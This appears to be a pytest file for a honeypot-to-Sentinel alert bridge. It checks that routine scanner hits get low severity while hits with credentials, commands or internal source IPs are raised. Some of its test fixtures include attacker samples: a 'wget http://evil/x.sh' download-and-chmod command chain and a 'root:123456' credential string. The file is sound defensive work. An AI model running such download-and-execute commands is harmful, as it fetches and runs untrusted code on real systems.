"""An ordinary honeypot hit is not an incident.

The honeypot is exposed precisely so that scanners hit it. In one
morning there were 254 of them and all of them went to Sentinel as "high", so
they drowned out real problems (such as a disk with bad sectors).
"""
import pytest

import bridge
import conf as _conf


def _hit(**extra):
    e = {"type": "attack", "protocol": "ssh", "dst_port": 2222,
         "src_ip": "195.184.76.212", "country": "United States", "isp": "ONYPHE SAS"}
    e.update(extra)
    return e


def test_ordinary_hit_is_low(monkeypatch):
    monkeypatch.setattr(_conf, "SENTINEL_HIT_SEVERITY", "low", raising=False)
    assert bridge._translate(_hit())["severity"] == "low"


def test_severity_is_configurable(monkeypatch):
    monkeypatch.setattr(_conf, "SENTINEL_HIT_SEVERITY", "medium", raising=False)
    assert bridge._translate(_hit())["severity"] == "medium"


@pytest.mark.parametrize("extra", [
    {"credentials": "root:123456"},
    {"commands": "wget http://evil/x.sh"},
    {"payload": "cd /tmp; wget http://evil/x.sh; chmod +x x.sh"},
    {"payload": "A" * 250},
])
def test_notable_hit_is_raised(monkeypatch, extra):
    """Only when the attacker achieves something is it an event — not a mere scan."""
    monkeypatch.setattr(_conf, "SENTINEL_HIT_SEVERITY", "low", raising=False)
    monkeypatch.setattr(_conf, "SENTINEL_NOTABLE_SEVERITY", "medium", raising=False)
    assert bridge._translate(_hit(**extra))["severity"] == "medium"


@pytest.mark.parametrize("ip", ["10.0.0.5", "192.168.77.50", "172.16.3.9"])
def test_hit_from_own_network_is_raised(monkeypatch, ip):
    """A hit from our own network is not ordinary internet noise."""
    monkeypatch.setattr(_conf, "SENTINEL_HIT_SEVERITY", "low", raising=False)
    monkeypatch.setattr(_conf, "SENTINEL_NOTABLE_SEVERITY", "medium", raising=False)
    assert bridge._translate(_hit(src_ip=ip))["severity"] == "medium"


@pytest.mark.parametrize("ip", ["172.15.0.1", "172.32.0.1", "8.8.8.8"])
def test_public_ip_stays_low(monkeypatch, ip):
    """Addresses around the 172.16-31 range must not be caught by mistake."""
    monkeypatch.setattr(_conf, "SENTINEL_HIT_SEVERITY", "low", raising=False)
    assert bridge._translate(_hit(src_ip=ip))["severity"] == "low"


@pytest.mark.parametrize("payload", [
    "[ssh=SSH-2.0-libssh_0.9.6] SSH-2.0-libssh_0.9.6\n",
    "GET /admin HTTP/1.1",
    "HTTP/1.1",
    "",
])
def test_banner_is_not_interaction(monkeypatch, payload):
    """EVERY capture has a payload — even a bare banner. Its presence means nothing.

    The first version took `payload` as a sign of interaction, so every single hit
    would have been marked unusual and the change would have been useless. The sample is
    a real row from a production database.
    """
    monkeypatch.setattr(_conf, "SENTINEL_HIT_SEVERITY", "low", raising=False)
    assert bridge._translate(_hit(payload=payload))["severity"] == "low"
